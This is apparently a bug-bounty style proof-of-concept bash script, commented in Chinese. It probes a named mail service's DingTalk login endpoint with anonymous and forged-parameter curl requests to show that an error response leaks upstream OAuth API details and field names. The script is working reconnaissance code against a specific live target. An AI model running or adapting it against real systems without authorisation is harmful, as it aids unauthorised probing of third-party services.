#!/usr/bin/env bash
# mail.9g.com /rpc/v2/login/dingtalk 匿名可达 + 500 回显 gRPC/上游 API 地址
# 前置：可直连目标；不要走本机代理（--noproxy '*'）
set -u
T="${T:-https://mail.9g.com}"
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36}"
OUT="${OUT:-./dingtalk-leak}"
mkdir -p "$OUT"

echo "[1] 匿名，不带任何参数：期望 400 state cannot be blank"
curl -sS --noproxy '*' -D "$OUT/hdr1.txt" -o "$OUT/body1.txt" \
  -H "User-Agent: $UA" "$T/rpc/v2/login/dingtalk"
head -n 1 "$OUT/hdr1.txt"; cat "$OUT/body1.txt"; echo

echo "[2] 带任意 state：期望 400 dingtalkAuthCode cannot be blank（回显真实字段名）"
curl -sS --noproxy '*' -D "$OUT/hdr2.txt" -o "$OUT/body2.txt" \
  -H "User-Agent: $UA" "$T/rpc/v2/login/dingtalk?state=abc123"
head -n 1 "$OUT/hdr2.txt"; cat "$OUT/body2.txt"; echo

echo "[3] 带伪造非空 dingtalkAuthCode：期望 500，developerMessage 回显钉钉上游 API"
curl -sS --noproxy '*' -D "$OUT/hdr3.txt" -o "$OUT/body3.txt" \
  -H "User-Agent: $UA" "$T/rpc/v2/login/dingtalk?state=abc123&dingtalkAuthCode=fakecode123"
head -n 1 "$OUT/hdr3.txt"; cat "$OUT/body3.txt"; echo

echo "[判据] 第3步 HTTP 500 且无 Set-Cookie；响应含 api.dingtalk.com/v1.0/oauth2/userAccessToken 即成立（信息泄露，非登录绕过）"
grep -i '^set-cookie' "$OUT/hdr3.txt" || echo "no Set-Cookie"
